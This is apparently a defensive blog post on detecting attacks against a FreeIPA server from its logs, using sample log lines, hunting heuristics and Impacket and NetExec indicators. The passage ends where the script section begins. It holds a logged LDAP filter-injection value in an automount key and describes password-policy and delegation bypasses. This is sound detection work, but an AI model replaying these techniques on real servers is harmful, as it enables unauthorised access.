---
team: blue
title: "Found in Another Realm"
subtitle: "Part 2 of Lost in Another Realm: detecting attacks on FreeIPA"
description: "Detecting attacks on FreeIPA from its KDC, directory server, Apache and Samba logs, with hunting scripts and Suricata rules."
date: 2026-12-25 00:01:00 +0800  # after Part 1, so the older/newer links are in order
authors: [zavier]
---

> [Lost in Another Realm](/lost-in-another-realm.html) introduces FreeIPA, our lab, and the tests we'll look for here. We recommend reading it first.

In the first part, we tested familiar Active Directory (AD) techniques on a FreeIPA server. We renamed service tickets, ran into trouble with Impacket and NetExec, and reported six findings to Red Hat. This time, we're on the other side. If someone did the same to your server, would you notice?

To find out, we conducted the six tests again against `dc02` and ran unmodified copies of Impacket and NetExec. We left the server's logging configuration alone and captured our own traffic for the network rules. At the end of the post, you'll find two scripts, a set of Suricata rules, and the proofs of concept we used.

<div class="toc-container">
  <button class="toc-toggle" onclick="toggleToc()">Table of Contents</button>
  <div class="toc-content" id="tocContent">
    <ol>
      <li><a href="#why-not-reuse-the-rules-for-ad">Why Not Reuse the Rules for AD?</a></li>
      <li>
        <a href="#where-to-look">Where to Look</a>
        <ul>
          <li><a href="#what-we-found">What We Found</a></li>
        </ul>
      </li>
      <li>
        <a href="#detecting-the-dubious-findings">Detecting the Dubious Findings</a>
        <ul>
          <li><a href="#asking-without-a-name">Asking Without a Name</a></li>
          <li><a href="#a-change-of-password">A Change of Password</a></li>
          <li><a href="#keys-newer-than-the-password">Keys Newer Than the Password</a></li>
          <li><a href="#the-cookie-that-came-back">The Cookie That Came Back</a></li>
          <li><a href="#window-shopping-for-certificates">Window Shopping for Certificates</a></li>
          <li><a href="#stars-in-the-log">Stars in the Log</a></li>
        </ul>
      </li>
      <li><a href="#following-a-renamed-ticket">Following a Renamed Ticket</a></li>
      <li>
        <a href="#impacket-and-netexec">Impacket and NetExec</a>
        <ul>
          <li><a href="#one-encryption-type">One Encryption Type</a></li>
          <li><a href="#des-in-2026">DES, in 2026</a></li>
          <li><a href="#the-checksum-again">The Checksum, Again</a></li>
          <li><a href="#failed-impersonation">Failed Impersonation</a></li>
          <li><a href="#on-the-wire">On the Wire</a></li>
          <li><a href="#at-the-directory">At the Directory</a></li>
        </ul>
      </li>
      <li><a href="#evaluating-the-indicators">Evaluating the Indicators</a></li>
      <li><a href="#results-from-our-lab">Results from Our Lab</a></li>
      <li><a href="#where-to-start">Where to Start</a></li>
      <li>
        <a href="#scripts">Scripts</a>
        <ul>
          <li><a href="#ipa_huntpy">ipa_hunt.py</a></li>
          <li><a href="#keytab_driftpy">keytab_drift.py</a></li>
          <li><a href="#impacketrules">impacket.rules</a></li>
        </ul>
      </li>
      <li>
        <a href="#proofs-of-concept">Proofs of Concept</a>
        <ul>
          <li><a href="#shared-client">Shared Client</a></li>
          <li><a href="#anonymous-lookups">Anonymous Lookups</a></li>
          <li><a href="#password-change">Password Change</a></li>
          <li><a href="#keytab-with-a-one-letter-password">Keytab With a One-Letter Password</a></li>
          <li><a href="#session-after-a-logout">Session After a Logout</a></li>
          <li><a href="#certificate-list">Certificate List</a></li>
          <li><a href="#automount-wildcard">Automount Wildcard</a></li>
          <li><a href="#stock-impacket-and-netexec">Stock Impacket and NetExec</a></li>
        </ul>
      </li>
    </ol>
  </div>
</div>

## Why Not Reuse the Rules for AD?

If you already watch your domain controllers for Kerberos attacks, you probably rely on Windows events like [4768](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4768) (a ticket-granting ticket was requested) and [4769](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4769) (a service ticket was requested). A FreeIPA server has neither. On our server, MIT Kerberos logged ticket requests in `krb5kdc.log`. To follow what happened next, we also needed the directory server, Apache, and Samba logs.

Moving the rules over to a new log format isn't enough either. A common way to spot Kerberoasting is to look for service tickets encrypted with RC4, and our FreeIPA server [refused RC4](/lost-in-another-realm.html#no-hashes-here) each time we asked for it. That rule would stay quiet, which is easy to mistake for good news.

The differences can work in your favor, too. In our lab, several tools built for AD left distinctive errors in the FreeIPA logs.

We're not the first to look at detections for FreeIPA. RED Security SOC has a guide in [two](https://habr.com/ru/articles/905112) [parts](https://habr.com/ru/articles/905114) that covers password spraying, brute force, and access to keytab files. [R-Vision](https://habr.com/ru/companies/rvision/articles/825086/) looks at stolen credential caches, and [BI.ZONE](https://habr.com/ru/articles/922540) at [CVE-2024-3183](https://access.redhat.com/security/cve/CVE-2024-3183), which let any user request material to crack other users' passwords offline. These are all in Russian. There's also a 2026 conference paper, [Attacks on FreeIPA and Detection Mechanisms](https://ieeexplore.ieee.org/document/11706568). This post sticks to the issues we encountered in the first part, so read those as well if you're building your rules from scratch.

## Where to Look

Start with the service that handled the request.

![Requests for a ticket go to the KDC and end up in krb5kdc.log. LDAP goes to the directory server and its access log. The Web UI and API go through Apache, to access_log, error_log and the journal. File shares go to Samba, with one log for each client](../assets/img/found-in-another-realm/where-to-look.svg)

Here's where we looked on `dc02`. Your directory instance name, Samba log filenames, and Apache paths may differ. Red Hat documents the [standard IdM log locations](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/9/html-single/accessing_identity_management_services/index).

| Log | Path or command on `dc02` |
| --- | --- |
| KDC | `/var/log/krb5kdc.log` |
| Directory server | `/var/log/dirsrv/slapd-DEV-XENON-COM/access` |
| Apache | `/var/log/httpd/access_log` and `/var/log/httpd/error_log` |
| Samba | `/var/log/samba/log.<client address>` |
| [API audit over HTTP](https://freeipa.readthedocs.io/en/latest/designs/audit-ipa-api.html) | `journalctl -t /mod_wsgi -g IPA.API` |

Collect logs from every replica. A client can use more than one, and each server logs the requests it handles. The `/mod_wsgi` filter selects API calls through the web server. To include local calls as well, use `journalctl -g IPA.API`.

> In the examples, `198.51.100.5` is our test machine. FreeIPA runs in a container on `dc02` and sees its own address as `10.88.0.3`. The server logs in UTC. Our test machine was five hours behind. We've shortened some lines by omitting timings, fractional seconds, or prefixes. Check your patterns against your own logs.

### What We Found

All six tests left traces, but some were easier to interpret than others. For example, we could see a keytab request without knowing what password, if any, the client supplied.

| Activity | Where to look | What we could see |
| --- | --- | --- |
| [Anonymous AD lookups](#asking-without-a-name) | 389 Directory Server, `access` | An anonymous bind and an `extdom` request on the same connection |
| [Password change without the old one](#a-change-of-password) | Journal, `IPA.API` | The caller, operation, and result. Passwords are masked. |
| [One-letter passwords](#keys-newer-than-the-password) | `access` and the user's entry | A keytab request and, sometimes, a timestamp discrepancy |
| [Session used after a logout](#the-cookie-that-came-back) | Apache, `error_log` | The same credential cache after logout, when its name was logged |
| [Certificates listed anonymously](#window-shopping-for-certificates) | Apache, `access_log` | The source address, URL, and HTTP status. Dogtag recorded the caller as unidentified. |
| [Wildcard in an automount key](#stars-in-the-log) | Journal, `IPA.API` | The supplied key, command, and result |
| [Renamed ticket](#following-a-renamed-ticket) | `krb5kdc.log`, Samba | The delegation request and sometimes a Samba error. Neither proves a rename. |
| [Stock Impacket, Kerberos](#impacket-and-netexec) | `krb5kdc.log`, network | Request patterns seen in the versions we tested |
| [Stock Impacket and NetExec, LDAP](#at-the-directory) | `access`, network | Bind and search patterns seen in our lab |

## Detecting the Dubious Findings

Red Hat told us it didn't classify the [six findings we reported](/lost-in-another-realm.html#dubious-findings) as vulnerabilities. Of the six tests, we conducted two anonymously and four as `gatari-test`, a regular user with no administrative privileges.

### Asking Without a Name

The directory server logs the client address, bind, and request on separate lines. Follow the `conn` number on the same server. Within that connection, `op` pairs each operation with its result.

```plaintext
[24/Dec/2026:16:04:01 +0000] conn=3347 fd=239 slot=239 SSL connection from 198.51.100.5 to 10.88.0.3
[24/Dec/2026:16:04:01 +0000] conn=3347 op=0 BIND dn="" method=128 version=3
[24/Dec/2026:16:04:01 +0000] conn=3347 op=0 RESULT err=0 tag=97 nentries=0 dn=""
...
[24/Dec/2026:16:04:02 +0000] conn=3347 op=4 EXT oid="2.16.840.1.113730.3.8.10.4.1" name="IPA trusted domain ID mapper"
[24/Dec/2026:16:04:02 +0000] conn=3347 op=4 RESULT err=0 tag=120 nentries=0
```

`IPA trusted domain ID mapper` is the name of the `extdom` operation. Here, the successful simple bind with an empty distinguished name (`dn=""`) shows that the connection was [anonymous](https://www.rfc-editor.org/rfc/rfc4513.html#section-5.1.1). In our lab, SSSD on `ci01` and `dev01` authenticated with the host keytab. Their bind results looked like this.

```plaintext
dn="fqdn=ci01.dev.xenon.com,cn=computers,cn=accounts,dc=dev,dc=xenon,dc=com"
```

So match on any `extdom` request where the login isn't a host under `cn=computers`. The OID ends in `.10.4`, `.10.4.1` or `.10.4.2` depending on the version of the request, so cover all three.

The `extdom` line doesn't identify the account being looked up. Sometimes SSSD on the server searches the directory for an override of the security identifier (SID) at about the same time.

```plaintext
[24/Dec/2026:16:04:02 +0000] conn=3335 op=56 SRCH base="cn=Default Trust View,cn=views,cn=accounts,dc=dev,dc=xenon,dc=com" scope=2 filter="(&(objectClass=ipaOverrideAnchor)(ipaAnchorUUID=:SID:S-1-5-21-3167886032-1154977786-1088930362-500))"
```

Treat those searches as leads. We asked for five SIDs and saw only two matching searches. We'd looked up the other three earlier that day, so SSSD may have cached the answers. We also saw SIDs we hadn't requested, including those of groups the administrator belonged to.

To limit exposure, restrict LDAP and LDAPS access (TCP ports 389 and 636) to systems that need it. Account for replicas, enrolled hosts, administrators, and applications that use the directory.

### A Change of Password

The API audit records the caller, command, result, and arguments in the journal. In these entries, FreeIPA masks the password fields.

```plaintext
2026-12-24T16:04:11.087846+0000 dc02.dev.xenon.com /mod_wsgi[283]: [IPA.API] gatari-test@DEV.XENON.COM: passwd: ACIError [ldap2_140381417604336] {"principal": "gatari-test@DEV.XENON.COM", "password": "********", "current_password": "********", "version": "2.251"}
2026-12-24T16:04:11.570494+0000 dc02.dev.xenon.com /mod_wsgi[282]: [IPA.API] gatari-test@DEV.XENON.COM: user_mod: SUCCESS [ldap2_140381417603952] {"uid": "gatari-test", "userpassword": "********", "random": false, "rights": false, "all": false, "raw": false, "version": "2.251", "no_members": false}
```

In our test, we supplied the wrong current password to `passwd`. The log shows `ACIError`. Less than half a second later, `user_mod` succeeded for the same account.

Look for `user_mod` calls where `uid` matches the caller's username and either `userpassword` is present or `"random": true` requests a generated password. Check the result before counting a change. The script flags failed attempts too.

Both `ipa passwd` and the Web UI use `passwd` for self-service changes, and the Web UI [asks for the current password](https://github.com/freeipa/freeipa/blob/release-4-13-4/install/ui/src/freeipa/user.js#L847-L852). A user may also legitimately change their own password with `ipa user-mod`. A failed `passwd` just beforehand gives you a reason to follow up.

> Direct LDAP changes don't appear in the API audit. A `MOD` line in the access log identifies the entry. To see which attributes changed, check the [directory audit log](https://docs.redhat.com/en/documentation/red_hat_directory_server/12/html/monitoring_server_and_database_activity/assembly_configuring-log-files_monitoring-server-and-database-activities) (`nsslapd-auditlog-logging-enabled`). It was off on our server. Restrict access if you enable it, since it can contain sensitive values.

### Keys Newer Than the Password

In the first part, a user gave themselves the password `a` through a keytab request, which skips the password policy. This request is another extended operation, this time with an OID ending in `.10.5`. An [older version](https://github.com/freeipa/freeipa/blob/release-4-13-4/daemons/ipa-slapi-plugins/ipa-pwd-extop/ipa_pwd_extop.c#L69) of it ends in `.10.1`, and still works:

```plaintext
[24/Dec/2026:16:04:17 +0000] conn=3357 op=0 RESULT err=0 tag=97 nentries=0 dn="uid=gatari-test,cn=users,cn=accounts,dc=dev,dc=xenon,dc=com"
...
[24/Dec/2026:16:04:17 +0000] conn=3357 op=3 EXT oid="2.16.840.1.113730.3.8.10.5" name="IPA Password Manager"
```

These entries don't tell us who the request was for or whether the client supplied a password. A request may simply read existing keys. Look for either OID on connections bound as users under `cn=users`. Expect some administrative activity. We saw `admin` during enrollment of both `ci01` and `dev01`.

Our lab policy gave passwords a 90-day lifetime. When a user changed their own password, `krbLastPwdChange` and `krbPasswordExpiration` were 90 days apart. When an administrator reset the password, the two timestamps were identical. A request for new keys [updated `krbLastPwdChange`](https://github.com/freeipa/freeipa/blob/release-4-13-4/daemons/ipa-slapi-plugins/ipa-pwd-extop/ipa_pwd_extop.c#L898) and left the expiration time alone.

| Event for `gatari-test` (UTC) | `krbLastPwdChange` | `krbPasswordExpiration` | Interval |
| --- | --- | --- | --- |
| After a password change | `20261224122659Z` | `20270324122659Z` | 90 days |
| After a keytab request | `20261224160418Z` | `20270324160411Z` | 7 seconds short of 90 days |

Why did the expiration time change between rows? We changed the password again at 16:04:11 UTC. The keytab request came seven seconds later, at 16:04:18.

[`keytab_drift.py`](#keytab_driftpy) flags intervals more than two seconds away from a whole number of days. Here's what it printed for our example.

```plaintext
gatari-test: keys from 2026-12-24 16:04:18, password expires 2027-03-24 16:04:11
```

This check can still help after the logs have rotated. A later password change can erase the discrepancy, and a key change a whole number of days later can go unnoticed. Random keys and manually set expiration dates can also produce a match. The script lists entries with no expiration date separately. Verify the account's intended use before resetting a password, since a reset also replaces the keys.

### The Cookie That Came Back

On `dc02`, Apache's `mod_auth_gssapi` used [unique credential cache names](https://github.com/gssapi/mod_auth_gssapi#gssapidelegccacheunique). An unrelated warning in `error_log` exposed the cache name, which let us follow the same session across connections.

```plaintext
[Thu Dec 24 16:04:04.762211 2026] [:warn] [pid 286:tid 366] [client 198.51.100.5:35442] failed to set perms (3140) on file (/run/ipa/ccaches/gatari-test@DEV.XENON.COM-tiHBU3)!, referer: https://dc02.dev.xenon.com/ipa
[Thu Dec 24 16:04:04.783349 2026] [wsgi:error] [pid 282:tid 460] [remote 198.51.100.5:35442] ipa: INFO: [jsonserver_session] gatari-test@DEV.XENON.COM: session_logout(version='2.251'): SUCCESS
[Thu Dec 24 16:04:04.827209 2026] [:warn] [pid 286:tid 368] [client 198.51.100.5:35452] failed to set perms (3140) on file (/run/ipa/ccaches/gatari-test@DEV.XENON.COM-tiHBU3)!, referer: https://dc02.dev.xenon.com/ipa
[Thu Dec 24 16:04:05.154765 2026] [wsgi:error] [pid 281:tid 463] [remote 198.51.100.5:35452] ipa: INFO: [jsonserver_session] gatari-test@DEV.XENON.COM: user_show('gatari-test', version='2.251'): SUCCESS
```

The logout succeeded on client port 35442. About 44 milliseconds later, the same cache name appeared on port 35452, followed by a successful `user_show`. A request already in flight during logout can produce a similar sequence. Look for repeated activity and check the API results before concluding that someone reused a stolen session.

Your server may never emit that warning. If `mod_auth_gssapi` exposes the cache name in [its environment variable](https://github.com/gssapi/mod_auth_gssapi#gssapidelegccacheenvvar) (by default, `KRB5CCNAME`), Apache can [log it](https://httpd.apache.org/docs/2.4/mod/mod_log_config.html#formats) with `%{KRB5CCNAME}e`. For a [`TransferLog` in `ssl.conf`](https://github.com/freeipa/freeipa/blob/release-4-13-4/ipaplatform/redhat/tasks.py#L587-L593), set the active format with a single-argument [`LogFormat`](https://httpd.apache.org/docs/2.4/mod/mod_log_config.html#logformat). Defining a nickname alone leaves the active format unchanged. The script below reads the warning format shown above.

Without a cache name, look for API calls after logout with no intervening login by that user. Two browsers signed in to the same account can produce the same pattern.

In our test, [resetting the password left the session usable](/lost-in-another-realm.html#logged-out-still-in). If you suspect session theft, follow your incident response procedure and verify that access has ended.

### Window Shopping for Certificates

In our lab, Dogtag returned certificate listings without requiring us to sign in. Here's what Apache recorded in `access_log`.

```plaintext
198.51.100.5 - - [24/Dec/2026:16:04:10 +0000] "GET /ca/rest/certs?size=3 HTTP/1.1" 200 1004
```

All 21 searches from FreeIPA itself came from the server's own address and went to `/ca/v2/certs/search`. The other searches came from our test machine.

Review `GET` and `POST` requests to paths starting with `/ca/rest/certs`, `/ca/v1/certs`, or `/ca/v2/certs`. These paths also cover individual certificates. Check the HTTP status and compare the source addresses with those of your replicas and any legitimate certificate clients.

Apache gives us the source address. Dogtag's audit entry tells us the caller was unidentified (`$Unidentified$`). Compare the two when investigating an anonymous request.

```plaintext
[AuditEvent=AUTHZ][SubjectID=$Unidentified$][Outcome=Success][aclResource=<null>][Op=<null>][Info=ACL mapping not found; OK:CertResource.listCerts] authorization success
```

### Stars in the Log

The API audit records the supplied automount key, even when the search fails.

```plaintext
[IPA.API] gatari-test@DEV.XENON.COM: automountkey_show: SUCCESS [ldap2_140381417603952] {"automountlocationcn": "default", "automountmapautomountmapname": "auto.master", "rights": false, "automountkey": "/*", ...}
[IPA.API] gatari-test@DEV.XENON.COM: automountkey_show: BadSearchFilter [ldap2_140381417607232] {"automountlocationcn": "default", "automountmapautomountmapname": "auto.master", "rights": false, "automountkey": ")(automountinformation=", ...}
```

Match on `*`, `(`, `)` or `\` in `automountkey`, for `automountkey_show`, `automountkey_mod` and `automountkey_del`. Leave out a key that is only `*`, as that's the normal [wildcard entry](https://man7.org/linux/man-pages/man5/autofs.5.html) in an automount map.

Prioritize successful `automountkey_del` calls. If a share disappeared, compare the key in the log with the name of the missing entry.

## Following a Renamed Ticket

In the first part, we used a service that may only delegate to `host/dc02` and `ldap/dc02`, got a ticket for `host/dc02`, and [renamed it](/lost-in-another-realm.html#same-trick-another-realm) to `cifs/dc02`. The rename happened on the client. The server logs let us follow the steps on either side of it.

![The KDC logs a ticket for host/dc02. Renaming it to cifs/dc02 leaves nothing in any log. Samba then logs that it has no key for the cifs ticket, but only if it refuses it](../assets/img/found-in-another-realm/renamed-ticket.svg)

On `dc02`, the KDC logged `CONSTRAINED-DELEGATION` for S4U2Proxy and `PROTOCOL-TRANSITION` for S4U2Self. Those lines name the user. In this example, the preceding request identifies the service and target. The KDC refused the first request and issued a ticket for the second.

```plaintext
198.51.100.5: NOT_ALLOWED_TO_DELEGATE: authtime 1798123614,  HTTP/altsvc-test.dev.xenon.com@DEV.XENON.COM for cifs/dc02.dev.xenon.com@DEV.XENON.COM, KDC can't fulfill requested option
... CONSTRAINED-DELEGATION s4u-client=gatari-test@DEV.XENON.COM
...
198.51.100.5: ISSUE: authtime 1798123614, etypes {rep=aes256-cts-hmac-sha1-96(18), tkt=aes256-cts-hmac-sha384-192(20), ses=aes256-cts-hmac-sha1-96(18)}, HTTP/altsvc-test.dev.xenon.com@DEV.XENON.COM for host/dc02.dev.xenon.com@DEV.XENON.COM
... CONSTRAINED-DELEGATION s4u-client=gatari-test@DEV.XENON.COM
```

[FreeIPA's API](/lost-in-another-realm.html#web-ui-and-api) routinely uses delegation. On `dc02`, the local HTTP service accounted for 229 of the 244 S4U2Proxy requests. The table includes both successful and rejected requests.

| From | Service | Target | Requests |
| --- | --- | --- | --- |
| `dc02` itself | `HTTP/dc02` | `ldap/dc02` | 228 |
| `dc02` itself | `HTTP/dc02` | `cifs/dc02` | 1 |
| Our machine | `HTTP/altsvc-test` | `host/dc02` | 9 |
| Our machine | `HTTP/altsvc-test` | `ldap/dc02` | 5 |
| Our machine | `HTTP/altsvc-test` | `cifs/dc02` | 1 |

This quick check filters out the two familiar service and target combinations on `dc02`. It assumes the relevant request immediately precedes each delegation line. Check that assumption on a busy server.

```plaintext
$ grep -B1 CONSTRAINED-DELEGATION krb5kdc.log | grep TGS_REQ | grep -vE ' HTTP/dc02\S* for (ldap|cifs)/dc02'
```

For each service that normally delegates, record its expected targets and source addresses. Review deviations from that list. The command above checks names only, so check the source address separately.

At the other end, Samba logged a decryption failure.

```plaintext
gss_accept_sec_context failed with [Unspecified GSS failure.  Minor code may provide more information: Request ticket server cifs/dc02.dev.xenon.com@DEV.XENON.COM kvno 2 not found in keytab; keytab is likely out of date]
```

An outdated keytab is one possible explanation. In our test, the rejected ticket carried key version 2. [`kvno`](https://web.mit.edu/kerberos/krb5-latest/doc/user/user_commands/kvno.html) reported version 1 for a fresh CIFS ticket, and `klist -kte /etc/samba/samba.keytab` also showed version 1 for CIFS. That made a stale keytab less likely. Matching version numbers alone can't tell you whether the keys match or whether a ticket was renamed.

Samba can also report `found in keytab but cannot decrypt ticket`. In either case, check the KDC log for tickets recently issued to other services on the same host. In our [successful test](/lost-in-another-realm.html#the-missing-key), there was no Samba error to investigate.

## Impacket and NetExec

We tested Impacket 0.13.1 and the development build (`b2a46ae1`) from [the first part](/lost-in-another-realm.html#impacket-considerations). The patterns below tell us more about how a client builds requests than about the user's intent.

### One Encryption Type

Compare the encryption types in these three initial authentication requests (AS-REQs). Our enrolled client offered eight types. Each Impacket request offered one.

```plaintext
AS_REQ (8 etypes {aes256-cts-hmac-sha1-96(18), aes128-cts-hmac-sha1-96(17), aes256-cts-hmac-sha384-192(20), aes128-cts-hmac-sha256-128(19), UNSUPPORTED:des3-hmac-sha1(16), DEPRECATED:arcfour-hmac(23), camellia128-cts-cmac(25), camellia256-cts-cmac(26)}) 10.5.20.5: NEEDED_PREAUTH: host/dev01.dev.xenon.com@DEV.XENON.COM for krbtgt/DEV.XENON.COM@DEV.XENON.COM
AS_REQ (1 etypes {aes256-cts-hmac-sha1-96(18)}) 198.51.100.5: NEEDED_PREAUTH: gatari-test@DEV.XENON.COM for krbtgt/DEV.XENON.COM@DEV.XENON.COM
AS_REQ (1 etypes {DEPRECATED:arcfour-hmac(23)}) 198.51.100.5: BAD_ENCRYPTION_TYPE: gatari-test@DEV.XENON.COM for krbtgt/DEV.XENON.COM@DEV.XENON.COM, KDC has no support for encryption type
```

The first request came from `dev01`, the second from `getTGT.py` with a password, and the third from `getTGT.py -hashes`. `GetNPUsers.py` starts with the third one too, and then tries again with 18 and 17.

We also triggered the single-type rule with `kinit` by setting `permitted_enctypes` to a single type in `krb5.conf`. Check client policy before treating a match as suspicious.

### DES, in 2026

Both builds offered DES in their service ticket requests (TGS-REQs). The full lists differed.

| Version | Encryption types in a TGS-REQ |
| --- | --- |
| [0.13.1](https://github.com/fortra/impacket/blob/impacket_0_13_1/impacket/krb5/kerberosv5.py#L445-L452) | 23, 16, 3, and the type of the session key |
| Development build (`b2a46ae1`) | 18, 17, 23, 16, 3 |

Type 3 is `des-cbc-md5`. No other client in our sample offered it, including `dc01` when it requested tickets across the trust. This was our most useful single indicator in `krb5kdc.log`. It matched even when the KDC issued a ticket, as it did 92 times in our [modified Impacket tests](/lost-in-another-realm.html#the-missing-checksum). Offering DES doesn't mean the KDC selected it.

Some tests never reached the KDC. When we gave Impacket 0.13.1 a ticket from `kinit` in our lab, it stopped with `20 is not a valid EncryptionTypes` before sending a request. There was no corresponding entry in the KDC log.

### The Checksum, Again

In our tests, the unmodified client omitted the checksum on the service ticket request. The KDC logged the rejection.

```plaintext
TGS_REQ (5 etypes {aes256-cts-hmac-sha1-96(18), aes128-cts-hmac-sha1-96(17), DEPRECATED:arcfour-hmac(23), UNSUPPORTED:des3-hmac-sha1(16), UNSUPPORTED:des-cbc-md5(3)}) 198.51.100.5: PROCESS_TGS: authtime 0,  gatari-test@DEV.XENON.COM for ldap/dc02.dev.xenon.com@DEV.XENON.COM, Inappropriate type of checksum in message
```

We covered the cause in [the first part](/lost-in-another-realm.html#the-missing-checksum). Look for `PROCESS_TGS` together with `Inappropriate type of checksum in message`. The first string identifies a processing step where other errors can occur, including excessive clock skew.

Even on failure, this entry gives us the client principal and the requested service.

### Failed Impersonation

We saw three different errors during our [S4U2Self](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-sfu/02636893-7a1f-4357-af9a-b672e3e3de13) tests.

| Status in `krb5kdc.log` | What we did to get it |
| --- | --- |
| `S4U2SELF_CLIENT_NOT_OURS` | [Realm in lowercase](/lost-in-another-realm.html#capital-letters-matter) |
| `INVALID S4U2SELF OPTIONS` | S4U2Self together with user-to-user (`-u2u`) |
| `INVALID_S4U2SELF_CHECKSUM` | `getST.py -dmsa`, which is for AD's delegated Managed Service Accounts |

Neither unmodified build reached this point in our tests. Check the source host and service account against expected activity. A client configuration error can also cause a rejection, so the message alone doesn't establish that a service key was stolen.

### On the Wire

A network sensor sees more than the KDC writes down. This is the first request from each client, as captured on our side:

| Field | MIT `kinit` | Impacket |
| --- | --- | --- |
| `kdc-options` | `0x00000010` | `0x50800000` |
| Pre-authentication data | 149, 150 | 128 |
| `rtime` | Not sent | Same as `till` |

Clients implementing [RFC 6806](https://www.rfc-editor.org/rfc/rfc6806#section-11) must send type 149 (`PA-REQ-ENC-PA-REP`) in every AS-REQ. [Type 150](https://www.rfc-editor.org/rfc/rfc8070.html) is `PA_AS_FRESHNESS`. Windows and other clients also send Microsoft's [`PA-PAC-REQUEST`](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-kile/765795ba-9e05-4220-9bd3-b34464e413a7) (128). In our capture, the combination of type 128, the options above, and the absence of type 149 distinguished Impacket from `kinit`.

The KDC response in our test included the text `PROCESS_TGS` and [error 50](https://www.rfc-editor.org/rfc/rfc4120.html#section-7.5.9) in cleartext. The error indicates an inappropriate checksum type. It doesn't identify the client software or prove the checksum was absent.

We turned these into [Suricata rules](#impacketrules).

### At the Directory

Four things stand out in the directory server's access log. The first three are in these lines:

```plaintext
conn=3367 op=0 SRCH base="" scope=0 filter="(objectClass=*)" attrs="dnshostname defaultnamingcontext configurationnamingcontext rootdomainnamingcontext"
conn=3367 op=1 BIND dn="" method=138 version=3, Unknown bind method
conn=3367 op=1 RESULT err=2 tag=97 nentries=0
...
conn=3368 op=0 BIND dn="" method=sasl version=3 mech=GSS-SPNEGO
conn=3368 op=0 RESULT err=49 tag=97 nentries=0
...
conn=3373 op=0 BIND dn="user" method=sasl version=3 mech=GSS-SPNEGO
conn=3373 op=0 RESULT err=49 tag=97 nentries=0
```

1. We saw `method=138` when NetExec checked for NTLM using a [Sicily bind](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/8b9dbfb2-5b6a-497a-a533-7e709cb9a982). Our directory server logged `Unknown bind method`.
2. [Impacket's Kerberos login](https://github.com/fortra/impacket/blob/impacket_0_13_1/impacket/ldap/ldap.py#L302) supplied the literal `dn="user"` regardless of the account. We saw it on successful binds too.
3. `GSS-SPNEGO` with `err=49` tells us the bind failed with [invalid credentials](https://www.rfc-editor.org/rfc/rfc4511.html#appendix-A.2). We saw that with NTLM and with [a misformatted ticket](/lost-in-another-realm.html#ldap-wants-an-envelope). The error alone doesn't distinguish the two. SSSD on our hosts used `GSSAPI`. FreeIPA itself used `GSS-SPNEGO`.
4. A simple bind with a name that isn't a DN, like `gatari-test@dev.xenon.com`, is what tools for AD [send with a password](/lost-in-another-realm.html#wrong-name-wrong-login).

After a successful bind, check the search filters for signs that the client expects an AD schema.

| In the filter | Meaning in AD |
| --- | --- |
| `1.2.840.113556.1.4.` | Prefix shared by several [AD matching rules](https://learn.microsoft.com/en-us/windows/win32/adsi/search-filter-syntax), including bitwise comparisons |
| `samaccounttype`, `objectcategory` | Account type and object category |
| `samaccountname`, `admincount` | Logon name and an [indicator of administrative protection](https://learn.microsoft.com/en-us/windows/win32/adschema/a-admincount). It doesn't establish current group membership. |
| `serviceprincipalname` | [Service principal names](https://learn.microsoft.com/en-us/windows/win32/adschema/a-serviceprincipalname). Many legitimate applications query these. |
| `msds-` | Prefix used by many AD attributes, including those related to delegation and group managed service accounts |

An application configured for AD can send the same searches if someone points it at FreeIPA. Check the source and how often it makes those requests before raising an alert.

We dropped `configurationNamingContext` as a standalone indicator after `dc01` requested it during normal operation.

> With LDAPS or StartTLS, a passive network sensor generally can't read the encrypted LDAP traffic. Start with the directory server's access log.

## Evaluating the Indicators

| Signal in our lab | Match on | Why |
| --- | --- | --- |
| Good | DES (3) in a TGS-REQ | Appeared in both builds, even on successful requests |
| Good | `dn="user"` or `method=138` | Neither appeared in our routine client traffic. |
| Good | `extdom` without a host bind | SSSD on our enrolled hosts used host credentials |
| Fair | A single encryption type in an AS-REQ | A hardened `krb5.conf` can do the same |
| Fair | A checksum error | Other clients can trigger the same error |
| Poor | User agents | Our HTTPS access log omitted them, and clients can choose their own values |
| Poor | A single `PREAUTH_FAILED` | A mistyped password can cause this |
| Poor | One failed LDAP login | An application with outdated credentials can cause this |

The Impacket indicators describe client behavior. The log checks for Impacket didn't match our default runs of `kinit`, `kvno`, or `ldapsearch`. To investigate delegation independently of the client, [follow the KDC records](#following-a-renamed-ticket).

## Results from Our Lab

We used [`ipa_hunt.py`](#ipa_huntpy) to analyze about two days of logs from `dc02`, from installation on 22 December through testing on 24 December 2026. The table counts matches for selected rules, including repeated tests for both posts. One request can trigger several rules.

| Rule | Our machine | `ci01`, `dev01` and `dc01` |
| --- | --- | --- |
| `EXTDOM-NOT-A-HOST` | 32 | 0 |
| `KEYTAB-BY-USER` | 24 | 2 (`admin`, during enrollment) |
| `CERTS-LISTED` | 15 | 0 |
| `SESSION-AFTER-LOGOUT` | 1 | 0 |
| `AS-SINGLE-ETYPE` | 319 | 0 |
| `TGS-OFFERS-DES` | 172 | 0 |
| `TGS-NO-CHECKSUM` | 81 | 0 |
| `S4U2SELF-REJECTED` | 21 | 0 |
| `LDAP-SICILY-BIND` | 131 | 0 |
| `LDAP-BIND-NOT-A-DN` | 256 | 0 |
| `LDAP-SPNEGO-FAILED` | 412 | 0 |
| `LDAP-AD-FILTER` | 247 | 0 |

`USERMOD-OWN-PASSWORD` matched three times and `AUTOMOUNT-FILTER-CHARS` matched seven times. The API audit entries identify the caller but lack source addresses, so we couldn't split those counts by machine.

Our comparison group was just three machines with very little user activity. A zero here tells you what happened in that sample. Run the checks against a few weeks of your own logs to see how often routine activity triggers them.

## Where to Start

Start with `extdom` requests without a host bind, certificate searches from unexpected clients, and delegation outside your usual service and target pairs. For additional coverage, look for DES in a TGS-REQ and the literal `dn="user"` in LDAP binds.

The remaining checks are useful when you already have a reason to investigate. Neither script covers delegation, so review the [KDC entries](#following-a-renamed-ticket) separately.

## Scripts

### ipa_hunt.py

This script reads the log files in the order you supply them. Process one replica at a time, oldest files first, so connection numbers from different servers don't get mixed up. Repeat `--server` for each server address you want to exclude. This filter applies to matches attributed to those addresses. API audit matches are grouped by caller.

```plaintext
